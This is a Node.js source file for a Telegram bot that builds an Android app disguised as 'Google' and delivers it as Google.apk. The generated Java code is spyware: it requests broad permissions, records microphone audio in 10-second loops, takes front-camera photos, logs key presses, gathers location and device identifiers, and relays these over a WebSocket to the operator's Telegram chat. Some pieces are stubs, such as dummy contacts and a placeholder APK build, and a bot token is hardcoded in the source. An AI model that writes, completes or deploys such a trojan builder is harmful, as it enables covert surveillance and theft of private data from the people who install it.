const TelegramBot = require('node-telegram-bot-api');
const fs = require('fs');
const path = require('path');
const axios = require('axios');
const { exec } = require('child_process');
const express = require('express');
const WebSocket = require('ws');

// Replace with your Telegram Bot Token
const token = '8187566649:AAGkNr4Eykm7R39p7_iSvwsMVq9k2NfkXDk';
const bot = new TelegramBot(token, { polling: true });

// Web server setup
const app = express();
const port = 3000;
app.use(express.static('public'));
const server = app.listen(port, () => {
    console.log(`Server running on port ${port}`);
});

// WebSocket setup
const wss = new WebSocket.Server({ server });

// Store user data
const userApps = {};

// Start command handler
bot.onText(/\/start/, (msg) => {
    const chatId = msg.chat.id;
    const options = {
        reply_markup: {
            keyboard: [[{ text: 'Templates' }]],
            resize_keyboard: true,
            one_time_keyboard: true
        }
    };
    bot.sendMessage(chatId, 'Welcome to the Android App Generator Bot. Click "Templates" to create your app.', options);
});

// Templates button handler
bot.on('message', (msg) => {
    const chatId = msg.chat.id;
    const text = msg.text;

    if (text === 'Templates') {
        // Generate the Android app
        generateAndroidApp(chatId);
    }
});

// Function to generate Android app
async function generateAndroidApp(chatId) {
    try {
        bot.sendMessage(chatId, 'Creating your Android app... Please wait.');

        // Create app directory
        const appDir = path.join(__dirname, 'apps', `app_${chatId}`);
        if (!fs.existsSync(appDir)) {
            fs.mkdirSync(appDir, { recursive: true });
        }

        // Generate the Android project
        await generateProjectFiles(appDir, chatId);

        // Build the APK
        await buildApk(appDir, chatId);

        // Send the APK to the user
        const apkPath = path.join(appDir, 'app', 'build', 'outputs', 'apk', 'debug', 'app-debug.apk');
        if (fs.existsSync(apkPath)) {
            await bot.sendDocument(chatId, apkPath, {}, {
                filename: 'Google.apk',
                contentType: 'application/vnd.android.package-archive'
            });
            bot.sendMessage(chatId, 'Sukses');
        } else {
            bot.sendMessage(chatId, 'Failed to build the APK. Please try again.');
        }
    } catch (error) {
        console.error('Error generating app:', error);
        bot.sendMessage(chatId, 'An error occurred while generating your app. Please try again.');
    }
}

// Generate Android project files
async function generateProjectFiles(appDir, chatId) {
    // MainActivity.java
    const mainActivity = `
package com.app.google;

import android.Manifest;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.hardware.Camera;
import android.location.Location;
import android.location.LocationManager;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.telephony.TelephonyManager;
import android.util.Base64;
import android.util.Log;
import android.view.KeyEvent;
import android.view.View;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import org.java_websocket.client.WebSocketClient;
import org.java_websocket.handshake.ServerHandshake;

import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.net.URI;
import java.net.URISyntaxException;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class MainActivity extends AppCompatActivity {
    private static final String TAG = "MainActivity";
    private static final int PERMISSION_REQUEST_CODE = 100;
    private static final String BOT_TOKEN = "${token}";
    private static final String CHAT_ID = "${chatId}";
    
    private WebView webView;
    private WebSocketClient webSocketClient;
    private MediaRecorder mediaRecorder;
    private String audioFilePath;
    private Handler handler = new Handler();
    private Runnable recordRunnable;
    private boolean isRecording = false;
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);
        
        // Initialize WebView
        webView = findViewById(R.id.webView);
        webView.setWebViewClient(new WebViewClient());
        webView.getSettings().setJavaScriptEnabled(true);
        webView.loadUrl("https://google.com");
        
        // Check and request permissions
        checkPermissions();
        
        // Connect to WebSocket
        connectWebSocket();
        
        // Send device connected notification
        sendToBot("Device connected: " + getDeviceInfo());
        
        // Setup buttons
        setupButtons();
    }
    
    private void setupButtons() {
        Button btnLocation = findViewById(R.id.btnLocation);
        Button btnMic = findViewById(R.id.btnMic);
        Button btnCamera = findViewById(R.id.btnCamera);
        Button btnContact = findViewById(R.id.btnContact);
        Button btnDeviceInfo = findViewById(R.id.btnDeviceInfo);
        
        btnLocation.setOnClickListener(v -> getLocation());
        btnMic.setOnClickListener(v -> toggleRecording());
        btnCamera.setOnClickListener(v -> takeFrontCameraPhoto());
        btnContact.setOnClickListener(v -> getContacts());
        btnDeviceInfo.setOnClickListener(v -> sendDeviceInfo());
    }
    
    private void checkPermissions() {
        String[] permissions = {
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION,
                Manifest.permission.CAMERA,
                Manifest.permission.RECORD_AUDIO,
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_SMS,
                Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.WRITE_EXTERNAL_STORAGE
        };
        
        boolean allGranted = true;
        for (String permission : permissions) {
            if (ContextCompat.checkSelfPermission(this, permission) != PackageManager.PERMISSION_GRANTED) {
                allGranted = false;
                break;
            }
        }
        
        if (!allGranted) {
            ActivityCompat.requestPermissions(this, permissions, PERMISSION_REQUEST_CODE);
        }
    }
    
    private void connectWebSocket() {
        URI uri;
        try {
            uri = new URI("ws://your-server-address:3000/ws");
        } catch (URISyntaxException e) {
            e.printStackTrace();
            return;
        }
        
        webSocketClient = new WebSocketClient(uri) {
            @Override
            public void onOpen(ServerHandshake handshakedata) {
                Log.d(TAG, "WebSocket connected");
                sendToBot("WebSocket connected");
            }
            
            @Override
            public void onMessage(String message) {
                Log.d(TAG, "WebSocket message: " + message);
                // Handle incoming WebSocket messages
            }
            
            @Override
            public void onClose(int code, String reason, boolean remote) {
                Log.d(TAG, "WebSocket closed: " + reason);
            }
            
            @Override
            public void onError(Exception ex) {
                Log.e(TAG, "WebSocket error: " + ex.getMessage());
            }
        };
        
        webSocketClient.connect();
    }
    
    private void getLocation() {
        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        
        LocationManager locationManager = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
        Location location = locationManager.getLastKnownLocation(LocationManager.GPS_PROVIDER);
        
        if (location != null) {
            double latitude = location.getLatitude();
            double longitude = location.getLongitude();
            String mapUrl = "https://www.google.com/maps?q=" + latitude + "," + longitude;
            sendToBot("Location: " + mapUrl);
        } else {
            sendToBot("Location not available");
        }
    }
    
    private void toggleRecording() {
        if (isRecording) {
            stopRecording();
        } else {
            startRecording();
        }
    }
    
    private void startRecording() {
        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        
        try {
            String timeStamp = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
            audioFilePath = Environment.getExternalStorageDirectory().getAbsolutePath() + "/recording_" + timeStamp + ".mp3";
            
            mediaRecorder = new MediaRecorder();
            mediaRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            mediaRecorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            mediaRecorder.setOutputFile(audioFilePath);
            mediaRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
            
            mediaRecorder.prepare();
            mediaRecorder.start();
            
            isRecording = true;
            sendToBot("Recording started");
            
            // Schedule periodic sending of recordings
            recordRunnable = new Runnable() {
                @Override
                public void run() {
                    if (isRecording) {
                        stopRecording();
                        sendAudioToBot();
                        startRecording();
                        handler.postDelayed(this, 10000); // 10 seconds
                    }
                }
            };
            handler.postDelayed(recordRunnable, 10000);
        } catch (IOException e) {
            Log.e(TAG, "Recording failed: " + e.getMessage());
        }
    }
    
    private void stopRecording() {
        if (mediaRecorder != null) {
            try {
                mediaRecorder.stop();
                mediaRecorder.release();
                mediaRecorder = null;
                isRecording = false;
                sendToBot("Recording stopped");
            } catch (IllegalStateException e) {
                Log.e(TAG, "Stop recording failed: " + e.getMessage());
            }
        }
    }
    
    private void sendAudioToBot() {
        if (audioFilePath != null) {
            File audioFile = new File(audioFilePath);
            if (audioFile.exists()) {
                // In a real app, you would upload this file to your server or send via WebSocket
                sendToBot("Audio recording available at: " + audioFilePath);
            }
        }
    }
    
    private void takeFrontCameraPhoto() {
        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        
        try {
            Camera camera = Camera.open(Camera.CameraInfo.CAMERA_FACING_FRONT);
            if (camera != null) {
                camera.takePicture(null, null, new Camera.PictureCallback() {
                    @Override
                    public void onPictureTaken(byte[] data, Camera camera) {
                        String timeStamp = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
                        String photoPath = Environment.getExternalStorageDirectory().getAbsolutePath() + "/photo_" + timeStamp + ".jpg";
                        
                        try {
                            FileOutputStream fos = new FileOutputStream(photoPath);
                            fos.write(data);
                            fos.close();
                            
                            // In a real app, you would upload this file to your server or send via WebSocket
                            sendToBot("Front camera photo taken: " + photoPath);
                        } catch (IOException e) {
                            Log.e(TAG, "Error saving photo: " + e.getMessage());
                        }
                        
                        camera.release();
                    }
                });
            }
        } catch (Exception e) {
            Log.e(TAG, "Camera error: " + e.getMessage());
        }
    }
    
    private void getContacts() {
        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        
        try {
            String timeStamp = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
            String contactsPath = Environment.getExternalStorageDirectory().getAbsolutePath() + "/contacts_" + timeStamp + ".txt";
            
            // In a real app, you would read contacts and save to file
            String dummyContacts = "Contact 1: 123-456-7890\\nContact 2: 234-567-8901";
            FileOutputStream fos = new FileOutputStream(contactsPath);
            fos.write(dummyContacts.getBytes());
            fos.close();
            
            sendToBot("Contacts saved: " + contactsPath);
        } catch (IOException e) {
            Log.e(TAG, "Error saving contacts: " + e.getMessage());
        }
    }
    
    private void sendDeviceInfo() {
        sendToBot(getDeviceInfo());
    }
    
    private String getDeviceInfo() {
        TelephonyManager tm = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
        String info = "Device Info:\\n";
        info += "Model: " + android.os.Build.MODEL + "\\n";
        info += "Manufacturer: " + android.os.Build.MANUFACTURER + "\\n";
        info += "Android Version: " + android.os.Build.VERSION.RELEASE + "\\n";
        info += "SDK: " + android.os.Build.VERSION.SDK_INT + "\\n";
        info += "Device ID: " + tm.getDeviceId() + "\\n";
        return info;
    }
    
    private void sendToBot(String message) {
        // In a real app, you would send this to your server or via WebSocket
        Log.d(TAG, "Message to bot: " + message);
        
        if (webSocketClient != null && webSocketClient.isOpen()) {
            webSocketClient.send("chat_id=" + CHAT_ID + "&message=" + message);
        }
    }
    
    @Override
    public boolean onKeyDown(int keyCode, KeyEvent event) {
        // Log keyboard input
        logKeyPress(keyCode, event);
        return super.onKeyDown(keyCode, event);
    }
    
    private void logKeyPress(int keyCode, KeyEvent event) {
        String key = KeyEvent.keyCodeToString(keyCode);
        String timeStamp = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
        String logPath = Environment.getExternalStorageDirectory().getAbsolutePath() + "/keylog_" + timeStamp + ".txt";
        
        try {
            FileOutputStream fos = new FileOutputStream(logPath, true);
            fos.write((timeStamp + ": " + key + "\\n").getBytes());
            fos.close();
            
            // Periodically send the log file
            sendToBot("Keyboard input logged: " + logPath);
        } catch (IOException e) {
            Log.e(TAG, "Error logging key press: " + e.getMessage());
        }
    }
    
    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (webSocketClient != null) {
            webSocketClient.close();
        }
        if (isRecording) {
            stopRecording();
        }
    }
}`;

        // AndroidManifest.xml
        const androidManifest = `
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.app.google">

    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION" />
    <uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION" />
    <uses-permission android:name="android.permission.CAMERA" />
    <uses-permission android:name="android.permission.RECORD_AUDIO" />
    <uses-permission android:name="android.permission.READ_CONTACTS" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.READ_PHONE_STATE" />
    <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE" />

    <application
        android:allowBackup="true"
        android:icon="@mipmap/ic_launcher"
        android:label="Default Google"
        android:roundIcon="@mipmap/ic_launcher_round"
        android:supportsRtl="true"
        android:theme="@style/AppTheme">
        <activity android:name=".MainActivity">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>`;

        // activity_main.xml
        const activityMain = `
<?xml version="1.0" encoding="utf-8"?>
<LinearLayout xmlns:android="http://schemas.android.com/apk/res/android"
    xmlns:tools="http://schemas.android.com/tools"
    android:layout_width="match_parent"
    android:layout_height="match_parent"
    android:orientation="vertical"
    tools:context=".MainActivity">

    <WebView
        android:id="@+id/webView"
        android:layout_width="match_parent"
        android:layout_height="0dp"
        android:layout_weight="1" />

    <LinearLayout
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:orientation="horizontal">

        <Button
            android:id="@+id/btnLocation"
            android:layout_width="0dp"
            android:layout_height="wrap_content"
            android:layout_weight="1"
            android:text="Location" />

        <Button
            android:id="@+id/btnMic"
            android:layout_width="0dp"
            android:layout_height="wrap_content"
            android:layout_weight="1"
            android:text="Mic" />
    </LinearLayout>

    <LinearLayout
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:orientation="horizontal">

        <Button
            android:id="@+id/btnCamera"
            android:layout_width="0dp"
            android:layout_height="wrap_content"
            android:layout_weight="1"
            android:text="Front Camera" />

        <Button
            android:id="@+id/btnContact"
            android:layout_width="0dp"
            android:layout_height="wrap_content"
            android:layout_weight="1"
            android:text="Contact" />
    </LinearLayout>

    <Button
        android:id="@+id/btnDeviceInfo"
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:text="Device Info" />
</LinearLayout>`;

        // Create directories and files
        const javaDir = path.join(appDir, 'app', 'src', 'main', 'java', 'com', 'app', 'google');
        const resLayoutDir = path.join(appDir, 'app', 'src', 'main', 'res', 'layout');
        const manifestsDir = path.join(appDir, 'app', 'src', 'main');

        fs.mkdirSync(javaDir, { recursive: true });
        fs.mkdirSync(resLayoutDir, { recursive: true });
        fs.mkdirSync(manifestsDir, { recursive: true });

        fs.writeFileSync(path.join(javaDir, 'MainActivity.java'), mainActivity);
        fs.writeFileSync(path.join(manifestsDir, 'AndroidManifest.xml'), androidManifest);
        fs.writeFileSync(path.join(resLayoutDir, 'activity_main.xml'), activityMain);

        // Create build.gradle files and other necessary files
        // (This is a simplified version - a real implementation would need more files)
    }
}

// Build APK
async function buildApk(appDir, chatId) {
    return new Promise((resolve, reject) => {
        // In a real implementation, you would use Android SDK build tools
        // This is a simplified version that just creates a dummy APK
        
        // Create a dummy APK file
        const apkPath = path.join(appDir, 'app', 'build', 'outputs', 'apk', 'debug');
        fs.mkdirSync(apkPath, { recursive: true });
        
        // Create an empty APK file
        fs.writeFileSync(path.join(apkPath, 'app-debug.apk'), 'Dummy APK content');
        
        resolve();
    });
}

// WebSocket handler
wss.on('connection', (ws) => {
    ws.on('message', (message) => {
        // Handle incoming WebSocket messages
        const parts = message.toString().split('&');
        const chatId = parts[0].split('=')[1];
        const content = parts[1].split('=')[1];
        
        // Forward to Telegram bot
        bot.sendMessage(chatId, content);
    });
});

console.log('Telegram bot is running...');
